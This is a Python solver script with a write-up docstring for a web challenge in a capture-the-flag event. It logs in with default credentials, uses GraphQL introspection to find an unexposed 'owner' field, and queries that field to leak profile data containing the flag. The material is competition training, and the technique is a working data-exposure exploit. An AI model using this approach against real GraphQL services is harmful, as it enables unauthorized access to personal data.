#!/usr/bin/env python3
"""
Exploit / Solver for 'Secret Supernovas' [Web - 210 pts]
Event: CSS CTF 2026: Return of Nexus
Author: r00tK1ngX (Team: DTU_CTF)

Vulnerability / Core Insight:
- Target application runs SvelteKit with a `/login` page providing default credentials `cadet / star`.
- Authenticating sets a session cookie and unlocks the main page.
- Front-end JS bundle (`nodes/2.C521ycad.js`) reveals GraphQL queries sent to `/graphql`.
- Sending an Introspection query exposes full GraphQL types: `Star`, `Person`, `Galaxy`, and `Query`.
- While the frontend UI only queries `Star.name`, `spectralClass`, `magnitude`, `classification`, and `galaxy.name`,
  the `Star` type also exposes the `owner` field of type `Person`.
- Querying `stars { id name classification owner { id first_name last_name description } }` leaks
  sensitive owner profile details.
- Star ID 5 ("Black Canary") owned by Laurel Lance has description: `CSSCTF{we_l000ve_grafs}`.
"""
import requests

TARGET_URL = "http://34.116.80.78:9982"

def solve():
    session = requests.Session()
    
    # 1. Login with provided cadet credentials
    print(f"[*] Authenticating at {TARGET_URL}/login ...")
    r_login = session.post(f"{TARGET_URL}/login", data={"username": "cadet", "password": "star"})
    r_login.raise_for_status()

    # 2. Query GraphQL endpoint for stars with owner details
    print(f"[*] Querying GraphQL endpoint at {TARGET_URL}/graphql ...")
    query = """
    query LeakedStars {
      stars {
        id
        name
        classification
        owner {
          id
          first_name
          last_name
          description
        }
      }
    }
    """
    r_gql = session.post(f"{TARGET_URL}/graphql", json={"query": query})
    r_gql.raise_for_status()
    
    data = r_gql.json()
    stars = data.get("data", {}).get("stars", [])
    
    for star in stars:
        owner = star.get("owner") or {}
        desc = owner.get("description") or ""
        if "CSSCTF{" in desc:
            print(f"[+] Found Flag in Star '{star.get('name')}' (Owner: {owner.get('first_name')} {owner.get('last_name')}): {desc}")
            return desc
            
    raise ValueError("[-] Flag not found in GraphQL response!")

if __name__ == "__main__":
    solve()
